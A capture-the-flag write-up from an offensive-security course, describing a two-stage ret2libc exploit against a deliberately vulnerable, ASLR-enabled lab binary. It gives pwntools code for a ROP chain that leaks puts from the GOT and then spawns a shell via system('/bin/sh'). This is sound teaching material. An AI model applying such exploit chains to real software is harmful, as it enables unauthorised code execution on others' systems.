# Crystal Ball

**Category:** pwn / ret2libc with ASLR enabled · **Course:** Offensive Security (PoliTo)

## Challenge

Functionally the same shape as Dusty Scrolls (unbounded `gets()` into a 64-byte buffer, no canary), but run with ASLR enabled — the libc base changes on every connection, so the leak-then-pwn pattern actually matters here rather than being optional.

## Exploitation

**Stage 1 — leak:** ROP into `puts(puts@got)` and return to `main` for a second overflow.

```python
offset_rip = 72

payload1 = flat(
    b"A" * offset_rip,
    p64(elf.sym.pop_rdi_ret),
    p64(elf.got['puts']),
    p64(elf.plt['puts']),
    p64(elf.sym.main),
)
# ...
libc.address = leak_puts - libc.sym['puts']
```

**Stage 2 — pwn:** derive the libc base from the leaked `puts` address, then ROP `system("/bin/sh")` using libc's own gadget and string.

```python
ret_align = 0x000000000040101a          # bare `ret`, for 16-byte stack alignment
binish    = next(libc.search(b"/bin/sh\x00"))
system    = libc.sym['system']

stage2 = flat(
    b"a" * offset_rip,
    p64(ret_align),
    p64(elf.sym.pop_rdi_ret),
    p64(binish),
    p64(system),
)
```

## Files

- `main.c` — challenge source
- `Makefile` — build recipe (`-fno-stack-protector -no-pie`: no canary, fixed binary addresses; libc still ASLR'd)
- `ret2libc_aslr` — compiled challenge binary
- `libc.so.6` — target libc (needed so the exploit's offsets match)
- `solve.py` — working exploit (pwntools)

## Flag

`offsec{...redacted...}` — captured against the remote instance; redacted here per standard write-up etiquette.
